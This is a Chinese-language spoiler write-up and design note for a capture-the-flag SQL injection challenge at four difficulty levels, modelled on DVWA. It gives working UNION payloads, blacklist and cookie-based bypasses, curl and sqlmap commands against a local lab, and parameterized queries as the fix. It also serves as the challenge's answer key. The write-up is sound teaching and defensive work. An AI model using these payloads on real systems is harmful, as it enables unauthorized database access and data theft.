# 06 四段難度的 SQL 注入：SOP 與出題設計（有雷）

## 解題 SOP（共通）
1. **判斷注入點類型**：`id=1'` 出錯 → 字串情境；`id=1 AND 1=2` 沒結果、`1 AND 1=1` 有結果 → 數字情境。
2. **欄位數**：`ORDER BY 1`、`ORDER BY 2`、`ORDER BY 3`… 第一個出錯的減一，或直接試 `UNION SELECT 1,2`。
3. **列舉結構**（SQLite）：`UNION SELECT name, sql FROM sqlite_master` → 看到 `secrets(id, flag)`。
4. **撈資料**：`UNION SELECT flag, 2 FROM secrets`。

## 各等級
| 等級 | 程式怎麼寫 | 為什麼擋不住 | payload |
|---|---|---|---|
| low | `WHERE id = '{id}'` | 完全沒處理 | `' UNION SELECT flag, 'x' FROM secrets-- ` |
| medium | 把 `'` 換成 `''`，但 `WHERE id = {id}` | 數字情境本來就不需要引號 | `0 UNION SELECT flag, 2 FROM secrets`（整條不用引號，連補欄位也用數字） |
| high | id 從 Cookie 讀、`.replace("UNION","")`、尾巴 `LIMIT 1` | 黑名單只取代一次且分大小寫；`--` 吃掉 LIMIT；改 Cookie 和改網址一樣容易 | Cookie `id=nope' UNIUNIONON SELECT flag, 'x' FROM secrets-- `（或直接小寫 `union`） |
| impossible | 型別檢查＋參數化查詢 `WHERE id = ?` | 資料與指令分離，注入不成立 | （打不動，這就是修法） |

指令範例：
```bash
curl -s 'http://127.0.0.1:8006/?level=medium&id=0%20UNION%20SELECT%20flag,2%20FROM%20secrets'
curl -s -b "id=nope' union select flag,'x' from secrets-- " 'http://127.0.0.1:8006/?level=high'
```
`sqlmap` 也打得穿 low/medium（`sqlmap -u '...&id=1' -p id`），但 high 的 Cookie 注入要加 `--level 2 --cookie`；先手打理解原理再用工具。

## 出題設計說明
- **核心手法（DVWA）**：同一個漏洞做成 low/medium/high/impossible 四個版本，讓玩家看出「每一層防禦為什麼不夠」，最後一層示範正確修法。這是設計「教學型靶場」最值得學的模式：難度不是換漏洞，而是逐步加上「看似有效、其實有洞」的防禦。DVWA 原始碼：[digininja/DVWA](https://github.com/digininja/DVWA)（`vulnerabilities/sqli/source/low.php … impossible.php`）。
- **PortSwigger 對照**：Web Security Academy 的 SQLi 實驗室同樣由「UNION 判斷欄位數 → 找可顯示欄位 → 撈資料」一步步拆成多個 lab，本題把這條線收進一題。
- **公平性設計**：資料庫唯讀開啟（玩家無法刪表害到別人；picoCTF dev-advice：有可變狀態的題要標示並改成每人一份實例）；錯誤訊息不回傳 SQL 細節，逼玩家用行為推斷。
- **難度旋鈕**：把結果改成只回「有／沒有」→ 布林盲注（L3）；完全不回顯 → 時間盲注（L4，注意網路延遲讓題目不穩，PPP 建議提供同網段 shell）；加 WAF 規則；換 PostgreSQL/MySQL 方言。
- **防禦對照**：參數化查詢（prepared statement）是唯一正解；黑名單、跳脫字元都不是。
